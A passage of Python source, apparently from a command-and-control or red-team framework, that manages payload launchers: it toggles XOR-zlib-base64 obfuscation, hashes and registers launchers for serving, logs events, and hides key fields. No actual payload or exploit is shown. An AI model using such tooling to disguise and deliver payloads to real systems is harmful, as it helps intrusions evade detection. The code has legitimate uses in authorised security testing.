        record["methods"][method] = self._method_command(record, method, bool(enabled))
        record["obfuscated"] = any(bool(value) for value in record["obfuscated_methods"].values())
        record["obfuscation_rounds"] = int(record.get("obfuscation_rounds", 0)) + (1 if enabled else 0)
        # The payload download variants are method-specific; normal download
        # remains the canonical source and obfuscated is served via ?variant=obfuscated.
        record["size"] = len(str(record["_normal_launcher"]).encode("utf-8"))
        record["launcher_hash"] = hashlib.sha256(str(record["_normal_launcher"]).encode("utf-8")).hexdigest()
        self.runtime.payload_sources[payload_id] = str(record["_normal_launcher"])
        self.runtime.active_payloads[active_token] = record
        self._persist_active_payload(active_token, record, str(record["_normal_launcher"]))
        self.store.event("payload.obfuscated" if enabled else "payload.deobfuscated", {
            "payload_id": payload_id,
            "method": method,
            "variant": "xor-zlib-base64",
            "rounds": record["obfuscation_rounds"],
        })
        return self.public(record)

    @staticmethod
    def public(record: dict) -> dict:
        private_fields = {"key_b64", "dh_private"}
        return {k: v for k, v in record.items() if k not in private_fields and not k.startswith("_")}
